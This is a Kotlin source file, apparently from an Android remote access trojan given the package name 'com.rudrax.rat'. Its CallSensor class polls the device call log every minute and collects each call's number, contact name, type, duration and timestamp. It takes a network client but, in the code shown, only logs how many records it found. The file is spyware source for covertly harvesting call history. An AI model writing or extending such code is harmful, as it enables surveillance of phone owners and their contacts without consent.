package com.rudrax.rat.sensors

import android.content.Context
import android.database.Cursor
import android.provider.CallLog as AndroidCallLog
import com.rudrax.rat.network.ApiClient
import com.rudrax.rat.network.CallLog
import kotlinx.coroutines.*
import java.text.SimpleDateFormat
import java.util.*

class CallSensor(private val context: Context, private val apiClient: ApiClient) {

    private val scope = CoroutineScope(Dispatchers.IO)
    private var isRunning = false

    fun start() {
        isRunning = true
        scope.launch {
            while (isActive && isRunning) {
                syncCallLogs()
                delay(60000)
            }
        }
    }

    fun stop() {
        isRunning = false
        scope.cancel()
    }

    private suspend fun syncCallLogs() = withContext(Dispatchers.IO) {
        try {
            val cursor: Cursor? = context.contentResolver.query(
                AndroidCallLog.Calls.CONTENT_URI,
                arrayOf(
                    AndroidCallLog.Calls.NUMBER,
                    AndroidCallLog.Calls.CACHED_NAME,
                    AndroidCallLog.Calls.TYPE,
                    AndroidCallLog.Calls.DURATION,
                    AndroidCallLog.Calls.DATE
                ),
                null,
                null,
                AndroidCallLog.Calls.DATE + " DESC"
            )

            val calls = mutableListOf<CallLog>()
            val sdf = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault())

            cursor?.use {
                while (it.moveToNext()) {
                    val number = it.getString(0) ?: continue
                    val name = it.getString(1)
                    val type = when (it.getInt(2)) {
                        AndroidCallLog.Calls.INCOMING_TYPE -> "incoming"
                        AndroidCallLog.Calls.OUTGOING_TYPE -> "outgoing"
                        AndroidCallLog.Calls.MISSED_TYPE -> "missed"
                        else -> "unknown"
                    }
                    val duration = it.getLong(3)
                    val date = it.getLong(4)

                    calls.add(
                        CallLog(
                            number = number,
                            name = name,
                            type = type,
                            duration = duration,
                            timestamp = sdf.format(Date(date))
                        )
                    )
                }
            }

            if (calls.isNotEmpty()) {
                android.util.Log.d("CallSensor", "Synced ${calls.size} call logs")
            } else {
                android.util.Log.d("CallSensor", "No calls to sync")
            }
        } catch (e: Exception) {
            android.util.Log.e("CallSensor", "Error syncing calls", e)
        }
    }
}